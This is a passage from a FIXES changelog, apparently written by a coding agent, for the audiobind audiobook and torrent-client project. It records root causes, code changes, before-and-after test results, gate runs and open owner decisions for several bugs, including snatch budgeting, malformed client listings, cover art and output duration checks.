# FIXES — pass/wq-2026-12-27-core-9

## 2026-12-27-core-9 — MED BUG — Unsatisfied snatches disappear from the budget after a category change

Target `pass/wq-2026-12-27-core-9` in `/opt/data/wt-wq-2026-12-27-core-9`, base `a4ae6b2`. Fix
commit `3c10234`. Source `review-2026-12-27-core-e52eb13.md`.

**Root cause.** `Watcher._budget` read `client.snatch_state(qbit_category())` and counted the
recorded hashes (`state.wishlist_snatch_hashes()`) that appeared in that listing. Every adapter
filters `snatch_state` by the category: qBittorrent `_info({"category": ...})`, a Deluge `label`
filter, Transmission `labels`, rTorrent `custom1`. Two cases hid a recorded torrent from
`WATCH_MAX_UNSATISFIED` even though it was still seeding and its hash was still recorded:
- the category setting was changed after the torrent was added;
- the torrent was adopted from another category.
A hidden torrent read the same as "the client forgot it", which counts as satisfied.

**What changed.**
- `snatch_state(category)` now also accepts `None`, meaning every category, on all four adapters:
  - qBittorrent sends no `category` key, because an empty `category=` means "uncategorized";
  - Deluge sends an empty filter dict;
  - Transmission and rTorrent skip the label / custom1 match in `_category`.
- A named category filters exactly as before.
- `Watcher._budget` now asks `snatch_state(None)` and still counts only recorded hashes, so other
  torrents in the client are never counted.
- `_holding` / `incomplete(qbit_category(), ...)` (`WATCH_MAX_INCOMPLETE`) still reads only the
  configured category, as the brief asks.
- The `clients/base.py` contract docstring and `docs/acquisition.md` (the budget paragraph) say so.

**Test.** `tests/test_core9_snatch_categories.py` has 17 tests: one class per adapter, using the
real adapter over the conformance test's fake transport (`test_client_conformance` harnesses). Two
recorded snatches are set up, one in `audiobooks` and one in `mam-old`, plus an unrecorded torrent.
- `_budget` counts both unsatisfied recorded snatches (2), and `_unsatisfied_hold` holds at limit 2.
- A satisfied snatch in the other category is not counted.
- `_holding` ignores incomplete torrents outside the configured category and holds on one inside it.
- `snatch_state(None)` lists both categories, and `snatch_state("audiobooks")` still filters.
- qBittorrent: `snatch_state(None)` calls `_info({})`, with no category key.

**Fails before, passes after.** `audiobind/` was checked out from `3c10234~1` and the new file was
run. Then `audiobind/` was restored from `3c10234`:

```
base adapters + watcher:  Ran 17 tests in 0.269s   FAILED (failures=9)
fix (3c10234):           Ran 17 tests in 0.276s   OK
```

The 9 failures cover every adapter: the cross-category budget and the `None` listing, plus the
qBittorrent no-key check. The 8 that pass both ways are the guards (the satisfied snatch, and the
incomplete limit staying category-scoped). The related files also pass: this file plus
`test_client_conformance`, `test_watcher_budget`, `test_qbit`, `test_client_{deluge,transmission,
rtorrent}`, `test_core8_malformed_listing` and `test_download_client_settings` gave `Ran 161 tests ... OK`.

**Gate** for `3c10234`, on an isolated `git archive` copy
(`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-9_gate.py 3c10234`). The logs are in
`/opt/data/briefs/gates/wq-2026-12-27-core-9-3c10234/`:

```
gate for 3c10234 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-9-3c10234/tree)
added lines over 110 chars: 0
$ ruff check audiobind/clients/base.py audiobind/clients/deluge.py audiobind/clients/qbittorrent.py audiobind/clients/rtorrent.py audiobind/clients/transmission.py audiobind/watcher.py tests/test_core9_snatch_categories.py  (full default+pyproject rules, informational)
  E501 Line too long (115 > 110)
      --> audiobind/watcher.py:2136:111
  Found 79 errors.
  [*] 2 fixable with `--fix`.
  (exit 1)
$ python3 -m unittest discover -s tests -q
  Ran 5290 tests in 1285.361s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The 79 informational findings are all pre-existing: 74 E501, 3 UP031 and 2 I001. `ruff check` on
the same six source files at base `a4ae6b2` gives the identical breakdown, and the new test file
is clean. An earlier version of this commit (`0e181cb`) added one line over 110 characters in
`deluge.py` and an unsorted import block in the test. That version also passed the suite
(`Ran 5290 tests in 1297.666s OK`, `FAILURES: none`, syntax ruff clean). The commit was amended
to fix both problems, and the gate above is the re-run on the amended sha.

**Left for the owner (observation, no decision needed for this finding).** The budget read now
fetches the client's whole torrent list once per cycle instead of one category. That is still one
request, with no hash list in the URL, so it does not grow with the snatch ledger. On a very large
seedbox the answer is bigger, though. Asking by hash instead (as `progress()` does) is the
alternative, but the recorded-hash list is never pruned, so a qBittorrent GET would grow without
bound.

No version bump, tag, push, merge, docker build, restart or deploy.

## 2026-12-27-core-8 — MED BUG — Malformed client listings count as proof that torrents disappeared

Target `pass/wq-2026-12-27-core-8` in `/opt/data/wt-wq-2026-12-27-core-8`, base `6e671bf`. Fix
commit `b18e5bf`. Source `review-2026-12-27-core-e52eb13.md`.

**Root cause.** Three adapters turned a listing answer of the wrong shape into an empty listing:
- `transmission.py` `_get`: `... if isinstance(torrents, list) else []`. `_rpc` already turns a
  missing or non-object `arguments` into `{}`, so this also covered "no arguments at all".
- `deluge.py` `_status`: `data if isinstance(data, dict) else {}`, including `"result": null`.
- `rtorrent.py` `_listing`: `for row in rows if isinstance(rows, list) else []`.

Every watcher read trusts an empty result. `_mark_downloaded` passed it to `_mark_missing`, so two
such cycles moved every `downloading` row to `error` with MISSING_NOTE, and Retry or the auto-retry
then searched again. `_budget` counted zero unsatisfied snatches, and `_holding` counted zero
incomplete torrents. qBittorrent's `_info` already raised `QbitError` for a non-list body, so it was
unaffected.

**What changed.** Each of the three listing calls now raises `ClientError(kind=ERROR)` ("... answered
<method> with something unexpected ...") unless the envelope has the right type: a list for
Transmission's `torrents`, an object for Deluge's result, an array for rTorrent's result. Only a
valid empty listing (`[]` / `{}`) reads as empty. `watcher.py` is untouched. Its three readers
already treat a `ClientError` as a failed read: `_mark_downloaded` leaves the rows alone and never
reaches `_mark_missing`, `_budget` returns `Budget(unknown=True)`, and `_holding` applies no limit
this cycle. Per-row filtering inside a valid listing is unchanged.

**Test.** `tests/test_core8_malformed_listing.py`, 7 tests, run against the real adapters with the
existing fakes:
- Every listing read (`progress`, `incomplete`, `snatch_state`) raises `ClientError`/ERROR for each
  malformed envelope:
  - Transmission: no `arguments`, `arguments` a list, no `torrents` key, `torrents` null, an object
    or a string.
  - Deluge: result null, a list, a string or `0`.
  - rTorrent: result a string, an int, a struct, or a reply with no value.
- A valid empty listing still reads as `{}` / `0` / `{}`, and a valid listing still reads normally.
- Watcher end to end, for each adapter with a malformed listing:
  - three `_mark_downloaded` cycles leave the row `downloading` with its note, with no `missing` in
    the summary and nothing in `_missing_seen`;
  - `_budget` comes back `unknown=True`.

**Fails before, passes after.** The commit's `audiobind/clients` was checked out from `HEAD~1` (base
adapters) and the new file was run, then the files were restored from HEAD:

```
FAIL: test_deluge (...TestMalformedListingsRaise.test_deluge) (case='null', read='progress')
... (one FAIL per malformed case x read, for all three adapters)
FAIL: test_a_malformed_snatch_listing_makes_the_budget_unknown (...) (client='transmission'|'deluge'|'rtorrent')
FAIL: test_two_malformed_reads_never_park_a_download_as_missing (...) (client='transmission'|'deluge'|'rtorrent')
Ran 7 tests in 0.064s
FAILED (failures=48)
```

With the fix: `Ran 7 tests ... OK`. The two valid-listing tests pass both ways, as intended. The
existing adapter and missing-torrent tests also pass (`Ran 63 tests ... OK` for this file +
`test_client_{transmission,deluge,rtorrent}` + `test_watcher_missing_torrent`).

**Gate** for `b18e5bf`, on an isolated `git archive` copy
(`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-8_gate.py b18e5bf`). The logs are in
`/opt/data/briefs/gates/wq-2026-12-27-core-8-b18e5bf/`:

```
gate for b18e5bf (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-8-b18e5bf/tree)
added lines over 110 chars: 0
$ ruff check audiobind/clients/deluge.py audiobind/clients/rtorrent.py audiobind/clients/transmission.py tests/test_core8_malformed_listing.py  (full default+pyproject rules, informational)
  E501 Line too long (116 > 110)
     --> audiobind/clients/transmission.py:126:111
  Found 8 errors.
  (exit 1)
$ python3 -m unittest discover -s tests -q
  Ran 5273 tests in 1201.009s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The 8 informational findings are all pre-existing E501 lines in the three adapters
(`add_torrent` signatures and refusal messages), none added by this commit. The commit adds no line
over 110 characters, and the new test file is clean.

**Left for the owner (observation, no decision needed for this finding).** This fix is limited to
the envelope, as the brief asks. Inside a valid listing, a single row that cannot be read is still
dropped, and for a tracked hash that reads as "not listed". Examples: a Transmission item with no
`hashString`, a Deluge value that is not an object, an rTorrent row that is not a 5-tuple, or a
non-numeric progress. qBittorrent behaves the same way. If such rows should count as an uncertain
read rather than an absence, that is a separate change to `_mark_missing` or the adapters.

No version bump, tag, push, merge, docker build, restart or deploy.

## 2026-12-27-core-7 — MED BUG — Replacing a book can overwrite a different file than the operator approved

Target `pass/wq-2026-12-27-core-7` in `/opt/data/wt-wq-2026-12-27-core-7`, base `cdb1094`. Test
commit `e2b6bd8`. Source `review-2026-12-27-core-e52eb13.md`.

**Duplicate of a landed fix. No code change.** The cited lines resolve at HEAD (`pipeline.py:746`
snapshot, `:754` `audit.replace_approved = True`, `:1025` `before = _publication_snapshot(...)`,
`:1044` `audit.output_collision = ""`). But HEAD already carries `374cf9e` (2026-12-29-core-5, entry
below), which fixes exactly this. `e52eb13` is not an ancestor of HEAD; the review was written
against a tree without that commit. At HEAD:
- `:755` records `audit.replace_identities`, the destination identities (type, inode, size,
  mtime_ns; keyed by name) the approval was given for.
- `_publish_recorded` `:1030-1041`: with a standing collision, any post-encode identity that differs
  clears `replace_approved` and refuses with `Output collision: <name> already exists, but it changed
  after Replace was approved...`, before an intent is created or anything is backed up. The row
  returns to review, so a fresh Replace is needed.
- `:1044` clears the collision only after that check passed.

So the brief's expected behaviour is already met: the approval is bound to the original identities,
and a fresh approval is needed if any of them changes. Re-fixing it would stack a second mechanism
on the first, so `pipeline.py` is untouched.

**What changed.** One regression test, in `tests/test_core5_replace_bound_to_identity.py`:
`test_a_same_size_same_mtime_swap_during_the_encode_is_not_replaced`. The existing tests swap in a
file of a different size or rewrite it in place. This one covers the case that relies on the inode
alone. During the encode, another application replaces the destination with a file of **identical
size and mtime** via temp + rename (what `rsync -t` or a tag editor does). The test asserts inside
the swap that size and mtime really match and the inode differs. It then asserts that the replace
is refused, that nothing was backed up, that no publication is pending, and that the stranger's
bytes are left in place.

**Fails before, passes after.** `/tmp/wq-2026-12-27-core-7_prefix_probe.py` builds a `git archive
HEAD` copy and runs `git apply -R` on only `374cf9e`'s `pipeline.py` hunks, so the later commits
stay intact:

```
===== worktree HEAD + new test (rc=0) =====
test_a_same_size_same_mtime_swap_during_the_encode_is_not_replaced ... ok
Ran 5 tests in 0.193s
OK
===== HEAD with 374cf9e pipeline.py hunks reverted (pre-fix) + new test (rc=1) =====
test_a_same_size_same_mtime_swap_during_the_encode_is_not_replaced ... FAIL
  line 109, in test_a_same_size_same_mtime_swap_during_the_encode_is_not_replaced
AssertionError: EncodeResult(path=.../Project Hail Mary.m4b', ..., size=7, ...) is not None
Ran 5 tests in 0.240s
FAILED (failures=4)
```

(Pre-fix, the stranger's file was backed up and replaced. The other three failures are core-5's own
change-during-encode tests; the control passes.)

**Gate** for `e2b6bd8`, on an isolated `git archive` copy
(`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-7_gate.py e2b6bd8`). The logs are in
`/opt/data/briefs/gates/wq-2026-12-27-core-7-e2b6bd8/`:

```
gate for e2b6bd8 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-7-e2b6bd8/tree)
added lines over 110 chars: 0
$ ruff check tests/test_core5_replace_bound_to_identity.py  (full default+pyproject rules, informational)
  All checks passed!
  (exit 0)
$ python3 -m unittest discover -s tests -q
  Ran 5266 tests in 1199.631s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

Matchbench was not run. Nothing in matching, tiering or unit selection changed (test-only commit).

**Needs decision (residual, not changed).** The approval is bound to the identities seen when
`convert_unit` **starts**, not to what the operator saw when they clicked Replace. The web
`replace` action carries no identity (`web.py:12967-12969` → `run_manual(replace=True)`). If the
destination changes after the click but before the book leaves the manual queue or gets
`CONVERT_LOCK`, the approval attaches to the new file. That window is usually seconds; with a full
queue it can be minutes. Closing it means a protocol change: record the collision identities on
the review row, have the Replace request echo them back (or a token for them), and have
`convert_unit` refuse on a mismatch. That changes the UI/request contract, so the owner decides
whether it's worth it. Nothing was implemented for it here.

## 2026-12-27-core-6 — MED BUG — A partial format upgrade can be skipped indefinitely after dry run

Target `pass/wq-2026-12-27-core-6` in `/opt/data/wt-wq-2026-12-27-core-6`, base `3e5361e`.
Fix commit `a3495c4`. Source `review-2026-12-27-core-e52eb13.md`. The cited lines resolve at the
base: `pipeline.py` `rec("ready", note="dry run - nothing written")` (now `:1762`), `rec` keeping
`kw["output"] = kept_output` (`:1699`), the `convert_unit` early returns (`:758`, `:766-769`), and
`prefetch.py:57-58`, the skip test `return Path(previous.output).exists()`.

**Root cause.** Take a book already published as M4B, with Output format switched to `M4B + MP3`
while Dry run is on. `convert_unit` finds the M4B verified and only the MP3 to do, logs
`[dry-run] would write ...mp3` and returns None. `nothing_written` records `ready` /
"dry run - nothing written". Because that record has no output of its own, `rec` keeps the published
file: the row's `output` is the M4B. Once Dry run is off, `daemon.scan_once` asks
`prefetch.already_decided`. For a `ready` row with an output that only checked that this one file
exists, so every ordinary scan skipped the book and the MP3 was never written. Only a forced
re-check would have reached it.

**What changed.** `audiobind/prefetch.py` `already_decided`: a `ready` row (Dry run off) counts as
decided only when its output exists **and** every format in the current `output_format` exists beside
it (same folder and name, its own extension). That is the same sibling rule `convert_unit` uses with
`at=` and `pipeline.missing_beside`. `encode.formats_for` / `config.effective_val` are imported
directly because `prefetch` does not import `pipeline`. Nothing else changed. A dry-run `ready` row
with no output, the `DECIDED` statuses and the C3 unmeasured rule behave as before. The next
ordinary scan re-audits the book, and `convert()` anchors on the kept M4B and adds only the MP3.
No doc describes the skip rule at this level (`docs/configuration.md` "Output format" already says a
book gets every requested file), so no doc changed.

**Tests.** New class `TestReadyRowOwesASiblingFormat` in `tests/test_pipeline_lows.py` (3 tests).
Each patches `config.CONFIG.output_format = "M4B + MP3"` with an empty `config._EFFECTIVE`, so a
leaked override cannot change the setting.
- a `ready` "dry run - nothing written" row whose output is an existing `B.m4b`, with no `B.mp3`, is
  not decided;
- the same row with `B.mp3` present is decided (published books are still skipped);
- `daemon.scan_once` over that row calls `process_unit` for `A/B`.

Fails before, passes after: HEAD's `prefetch.py` was put into a copy of the fixed tree
(`/tmp/wq-2026-12-27-core-6_prefail.py`). There, `python3 -m unittest
tests.test_pipeline_lows.TestReadyRowOwesASiblingFormat` gives `Ran 3 tests ... FAILED (failures=2)`:
`True is not false` and `Lists differ: [] != ['A/B']`. The third test passes both ways, as intended.
With the fix: `tests.test_pipeline_lows tests.test_prefetch` gives `Ran 35 tests ... OK`.

**Gate on `a3495c4`.** Isolated `git archive` copy, runner
`/opt/data/briefs/tools/wq_2026-12-27-core-6_gate.py`, report
`/opt/data/briefs/gates/wq-2026-12-27-core-6-a3495c4/summary.txt`:

```
gate for a3495c4 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-6-a3495c4/tree)
added lines over 110 chars: 0
$ ruff check audiobind/prefetch.py tests/test_pipeline_lows.py  (full default+pyproject rules, informational)
  E501 Line too long (118 > 110)
    --> tests/test_pipeline_lows.py:20:111
  Found 1 error.
  (exit 1)
$ python3 -m unittest discover -s tests -q
  Ran 5265 tests in 1205.037s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

The one E501 is line 20 (`def unit()`), which was already there before this change. No line this
commit added is over 110 characters. `ruff` is not on PATH in this sandbox; the runner calls
`/home/hermes/.hermes/home/.local/bin/ruff`. matchbench was not run: no matching, tiering or
unit-selection code changed.

**Needs decision (owner).** None for this finding. One adjacent behaviour was left as it is: a
`converted` row is in `DECIDED` and is still skipped by ordinary scans after Output format gains a
format. Adding the MP3 to already-converted books is still done through Re-check all / Retry. Making
ordinary scans do it would re-audit a whole converted library on a format change. That is a product
call and outside this finding.

## 2026-12-27-core-5 — MED BUG — A malformed torrent can reach the client and trigger a second download

Target `pass/wq-2026-12-27-core-5` in `/opt/data/wt-wq-2026-12-27-core-5`, base `33d37f7`.
Fix commit `8a9e062`. Source `review-2026-12-27-core-e52eb13.md`. The brief's line numbers are from
`e52eb13`. At the base, the check is `audiobind/tracker.py:1166` (`looks_like_torrent`). The add-error
branch is `audiobind/watcher.py:2043` (`present = digest and digest in qb.progress([digest])`) and
`:2053` (`uncertain=present is None`).

**Root cause.** There were two defects, and together they caused the second download.
- `looks_like_torrent` only sniffed the body: `body[:1] == b"d" and b"4:info" in body`. A body that
  was cut off, or had a non-dictionary `info`, passed that check. `qbit.info_hash` then returned `""`,
  and the body went to the download client.
- After an add error with that empty hash, `digest and digest in ...` evaluated to `""`, not `None`.
  So `uncertain=False`: the handoff read as a definite refusal, and for a credit-free torrent the row
  became eligible for auto-retry. The client might have taken the torrent before it timed out, so
  that retry could fetch it a second time.

**What changed.**
- `audiobind/clients/torrentfile.py`: new `is_complete_torrent(body)`. It returns True only when all
  of these hold:
  - the whole body is exactly one complete bencoded dictionary. Trailing ASCII whitespace is
    tolerated because it does not change the hash; any other trailing data is not;
  - every top-level key is a byte string;
  - `info` is present and is a dictionary;
  - `info_hash()` is non-empty.

  Truncation, bad bencode and very deep nesting (`RecursionError`) all return False instead of
  raising.
- `audiobind/tracker.py`: `looks_like_torrent` now uses that check, keeping the `MAX_BODY` cap.
  `TrackerClient.download` already turns a False here into `_bad_answer`, which raises a TrackerError
  and starts the backoff. So a malformed body never reaches the client, and the watcher's existing
  download-failure handling takes over.
- `audiobind/watcher.py` (the add-error branch): with no hash, `present = None`. That means "unknown",
  so the row is held for owner review and not auto-retried. An empty hash is also no longer looked up
  in the client. With a hash, behaviour is unchanged.
- No doc describes the old check, so no doc changed.

**Tests.**
- New file `tests/test_torrent_complete.py` (7 tests):
  - 10 malformed shapes are refused, both by `looks_like_torrent` and by `TrackerClient.download`
    (which also starts the backoff). Every one of them holds `4:info`, so every one passed the old
    check. The shapes: truncated inside info, truncated after info, missing the outer end, info not a
    dictionary, info a string, no info key, trailing junk, two dictionaries, a non-string key, and an
    odd key/value count;
  - complete torrents still pass, including one with a trailing CRLF;
  - deep nesting is refused, not raised;
  - in the watcher, a truncated download never reaches the client;
  - a hashless add error is held for review (`handoff_review = 1`), is never looked up, and is not
    auto-retried after 100 hours;
  - unchanged behaviour: a credit-free add error whose hash the client lacks is still auto-retried.
- Fails before, passes after: with only `tracker.py` and `watcher.py` reverted to base (the new helper
  kept), `python3 -m unittest tests.test_torrent_complete` gives `Ran 7 tests ... FAILED (failures=22)`.
  Those are 4 tests, 20 of the failures being subtests. With the fix it is OK.
- `tests/test_watcher_untrackable_handoff.py`: its `HASHLESS` fixture (`d7:comment8:x4:infoxe`) is now
  refused by the tracker. These tests cover the "client took it, but no hash is known" path, so they
  now patch `tracker.looks_like_torrent` to reach it. That path stays as a backstop. The fixture test
  also asserts that the tracker refuses the fixture.
- Related files run together before the commit (the new file, untrackable/uncertain handoff,
  tracker_client, qbit, watcher, search_ladder, query_safe, vpn_guard, search_strategy_authors):
  `Ran 279 tests ... OK`.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-5_gate.py 8a9e062`, an isolated
git-archive copy; logs in `/opt/data/briefs/gates/wq-2026-12-27-core-5-8a9e062/`):

```
gate for 8a9e062 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-5-8a9e062/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5262 tests in 1199.564s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
$ ruff check --statistics <touched files>   (informational, repo config)
  60	E501 	[ ] line-too-long
   3	UP031	[ ] printf-string-formatting
   1	I001 	[*] unsorted-imports
  Found 64 errors.
  [*] 1 fixable with `--fix`.
  (exit 1)
```

The informational ruff findings are all pre-existing. Running
`wq_2026-12-27-core-5_ruffbase.py 33d37f7 8a9e062` gives identical per-file counts at base and fix:
torrentfile E501 1, tracker E501 6, watcher E501 53 / I001 1 / UP031 3. No new finding.
`tests.matchbench` was not run: nothing in matching, tiering or unit selection changed.

**Needs decision.**
- Strictness. A body with non-whitespace bytes after the closing `e` is now refused. If the live
  tracker ever pads its `.torrent` answers, every download will fail with "did not return a
  .torrent" and back off. No live check was made; a live tracker call is a hard stop. The owner
  decides whether that strictness stays, and should check it first if downloads start failing.
- The check is structural only. It does not require `name`, `piece length` or `pieces` in `info`,
  because the existing fixtures are minimal. Requiring them is the owner's call.

# FIXES — pass/wq-2026-12-27-core-12

## 2026-12-27-core-12 — MED BUG — A missing cover can become an embedded cover from another edition

Target `pass/wq-2026-12-27-core-12` in `/opt/data/wt-wq-2026-12-27-core-12`, base `3271fb5`.
Fix commit `3e5d971`. Source `review-2026-12-27-core-e52eb13.md`. The brief's lines are from
`e52eb13`. At the base, the per-format fetch is `audiobind/encode.py:1137`
(`has_cover = catalog.download(...)`, inside `_encode`, whose public wrapper `encode()` is at 1056).
The publication check is `audiobind/pipeline.py:1015`
(`if any(result.cover is not None for result in results.values()):`).

**Root cause.** There were two separate defects.
- Each format's `_encode` called `catalog.download` for its own cover. In an M4B + MP3 run, the m4b
  could get art while the mp3's fetch failed, or the other way round, so the two files did not match.
- `_publish_recorded` added `cover.jpg` to the publication only when some format had a cover.
  Otherwise it never touched the existing `cover.jpg`. An approved Replace with another edition
  whose cover fetch failed therefore published the new audio beside the previous edition's
  `cover.jpg`. That file is what the Covers report, `/cover` and Audiobookshelf show.

**What changed.**
- `audiobind/encode.py`:
  - New dataclass `Artwork(path, fetched, found)`.
  - `encode()` and `_encode()` take `artwork=None`. With an `Artwork`, the first encode fetches the
    cover into `artwork.path`, and every later encode reuses that answer, found or not. Without one
    (a direct caller), the old behaviour stays: the cover is fetched into `work_dir/cover.jpg`.
  - Verification is unchanged: when there is a cover, it must be embedded.
- `audiobind/pipeline.py` (`_convert_unit`): one `encode.Artwork(work_dir / "cover.jpg")` per attempt,
  at the attempt root. It is passed to every format's encode, and `release_attempt` removes it with
  the rest of the attempt.
- `audiobind/pipeline.py` (`_publish_recorded`): adds a `retire` list. It holds `cover.jpg` when all
  of these are true:
  - no new cover is being written;
  - a `cover.jpg` exists;
  - at least one destination audio file being written already exists, so this is a replace or a
    re-encode, not just adding a missing format;
  - the existing cover is **not** provably Audiobind's file for this same ASIN in this folder.
    The proof is `_owned_before` (the manifest identity matches). `_owned_before` is now computed a
    few lines earlier, so this condition can use it.
- How a retired cover is handled:
  - It is backed up to `cover.jpg.bak-<stamp>`, like any replaced file.
  - It is listed in the journal's `writes` with an expected identity of `None` (absent). The
    existing recovery restores its backup on an incomplete publication, as it does for replaced
    audio. No change to `_settle_publication` was needed.
  - It is dropped from `audit.wrote`.
  - The log reads `removed cover.jpg: no cover was found for this book; the previous file is kept
    at <backup>`.
- `docs/development.md`, "Notes on correctness": a new bullet, "One cover per attempt, and never a
  stale one".

**Tests.** The new file `tests/test_core12_cover_once_per_attempt.py` has 8 tests:
- the real `encode.encode` for m4b then mp3 with one shared `Artwork`, where the second download
  would have failed: one fetch, and both results and both ffmpeg commands carry the same cover;
- the same with the first fetch failing: one fetch, and neither format has a cover;
- `convert_unit` passes one and the same `Artwork` to both formats of an attempt;
- an approved Replace of another edition with no cover found: `cover.jpg` is gone, the backup holds
  the old cover, the log names the backup, the row's manifest has no `cover.jpg`, and no publication
  is left pending;
- the same Replace with a cover found still replaces `cover.jpg`;
- an interrupted retirement (placing the m4b fails after the backups): both the old m4b and the old
  cover are restored, no `.bak` is left behind, and the journal is settled;
- a re-encode of the same edition with no cover found keeps its own `cover.jpg`, with no backup;
- adding a missing MP3 with no cover found leaves an owner-changed `cover.jpg` untouched.

Before the fix, with the source reverted to `HEAD` and the new test file kept, the run gave
`Ran 8 tests`, `FAILED (failures=1, errors=3)`. The three errors were the `artwork` keyword and
`encode.Artwork` not existing. The failure was "the previous edition's cover was left beside the new
audio". The other four tests guard behaviour that must not change, and pass both before and after.
After the fix, the new file plus `test_docs_links`, `test_book_tabs_doc`, `test_output_format`,
`test_d1_data_safety`, `test_core5_replace_bound_to_identity`, `test_covers`, `test_series_covers` and
`test_ffmpeg_hardening` gave `Ran 148 tests`, `OK`.

Preflight (`/opt/data/briefs/tools/wq_2026-12-27-core-12_ruffstats.py`, `git archive` copies):
- `ruff check --statistics` is identical at `3271fb5` and `3e5d971`: 1045 E501, 26 I001, 19 F401,
  16 B905, 14 UP031, 4 F541 and so on, `Found 1136 errors.` on both sides, with no invalid-syntax;
- the only non-E501 findings in the touched files are 2 B905s, at `encode.py:331` and `:348`.
  They were already there, on lines this fix does not touch;
- no added line is over 110 characters.

The match bench was not run, because no matching, tiering or unit-selection code changed.

**Gate** (`python3 -I /opt/data/briefs/tools/wq_2026-12-27-core-12_gate.py 3e5d971`, an isolated
`git archive` copy of the commit; logs in `/opt/data/briefs/gates/wq-2026-12-27-core-12-3e5d971/`):

```
gate for 3e5d971 (isolated copy /opt/data/briefs/gates/wq-2026-12-27-core-12-3e5d971/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5255 tests in 1206.430s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

**Needs decision (owner).** These choices were made on the safe side; confirm or change them:
- A replace with no cover found **removes** an unproven `cover.jpg` (it is backed up, never
  deleted). The book then shows no cover until a later re-encode finds one. The alternative is to
  keep it and flag it. That was not chosen, because it is exactly the stale cover this finding is
  about.
- A same-edition re-encode keeps `cover.jpg` only when the manifest proves Audiobind wrote it. A
  cover the owner put there by hand, or one from a row written before the manifest existed, is
  retired on a re-encode whose fetch fails. Say if a same-ASIN re-encode should always keep it.
- Adding only a missing format never touches `cover.jpg`, even when this attempt found no cover.
  If the existing file is not the right art, nothing here reports that.

## 2026-12-27-core-11 — MED BUG — Output verification can accept a missing duration or a truncated book

Target `pass/wq-2026-12-27-core-11` in `/opt/data/wt-wq-2026-12-27-core-11`, base `5614e0c`.
Fix commit `06a0434`. Source `review-2026-12-27-core-e52eb13.md`. The brief's line numbers are from
`e52eb13`. At the base, the same code is at `audiobind/encode.py` 1233-1249, and `duration_slack`
is at 1050.

**Root cause.** `_encode` set `duration = float(probe(temp_out).duration)`. It then did
`duration = float(audio[0].get("duration") or 0) or duration`. `probe()` returns the audio stream's
duration if there is one, and otherwise the *container's*. So an output whose AAC/MP3 stream gave no
duration was measured by its container. A chapter track can carry the container to the planned
length while the audio stops short. When both readings were 0, `abs(0 - 8) = 8` fell inside
`duration_slack(8, 1) = 10.05`, and an eight-second book was published unmeasured.

**What changed.**
- `audiobind/probe.py` gets two new functions:
  - `finite_seconds(value)` returns a positive, finite number of seconds. "N/A", "nan", "inf",
    values of 0 or less, and junk all give 0.0.
  - `audio_packet_seconds(path)` runs ffprobe with `-select_streams a:0 -show_entries
    packet=duration_time -of csv=p=0`. It uses the same `MEDIA_INPUT` protocol and demuxer
    whitelist as every other probe, and sums the packet durations. A packet with an unreadable,
    non-finite or negative duration makes the whole answer 0.0 (unmeasured), never a shorter sum.
    A zero-length packet just adds nothing. A non-zero exit, a timeout (`PACKET_PROBE_TIMEOUT =
    900` s) or an ffprobe that cannot be run also gives 0.0. Reading the packets decodes nothing.
- `audiobind/encode.py` (`_encode`): the output is measured as
  `finite_seconds(audio[0]["duration"]) or audio_packet_seconds(temp_out)`. The container fallback
  through `probe(temp_out)` is gone. If neither gives a length, it raises `RuntimeError("the output's
  AAC audio length could not be measured - it cannot be checked against the sources, so it was not
  published")`. That happens before the slack comparison and before publication. Tolerances are
  unchanged.
- `docs/development.md`, "Notes on correctness": a new bullet. It says the output side of the check
  is its audio, never its container, and that an unmeasurable output is refused.
- Five test harnesses gave the output's length only through the mocked `probe()` (the container
  path) and gave the stream no duration, which is exactly the case now refused. They now put that
  length on the audio stream, as ffprobe does for a real m4b or mp3. The files are
  `test_encode_correctness`, `test_fix_b2_unreadable_total`, `test_mixed_codec_concat`,
  `test_output_format` and `test_pcm_scratch`. Their assertions are unchanged.

**Tests.** The new file `tests/test_core11_output_audio_measured.py` has 9 tests:
- an 8 s book whose output measures 0 s (container 0, no stream duration, no packets) is refused
  with "could not be measured";
- a 600 s container carried by the chapter track, with packets summing to 300 s, fails as "files
  were dropped during the merge";
- the stream durations `N/A`, `nan`, `inf`, `-5`, `0`, `""` and `junk` fall back to the packet count:
  600.02 s passes, and 0 s is refused;
- a valid stream duration never triggers a packet count;
- `audio_packet_seconds` sums packets, and its ffprobe call carries `a:0` and `-format_whitelist`;
- a packet of `N/A`, `nan`, `inf` or `-0.02` gives 0.0;
- no packets, a non-zero exit, a timeout or an ffprobe that cannot run all give 0.0;
- `finite_seconds` behaves at the edges above;
- on a real AAC m4a of 12 s, made with ffmpeg, the packets count to 12.0 ± 0.1 s, and a missing
  file gives 0.0.

Before the fix, the new file run against a `git archive HEAD` copy gave `Ran 9 tests`,
`FAILED (failures=7, errors=13)`. Both headline cases failed with `RuntimeError not raised`. The
fallback cases failed with `Expected 'mock' to have been called once. Called 0 times`, and the probe
unit tests errored because the functions did not exist. After the fix, the new file and the encode
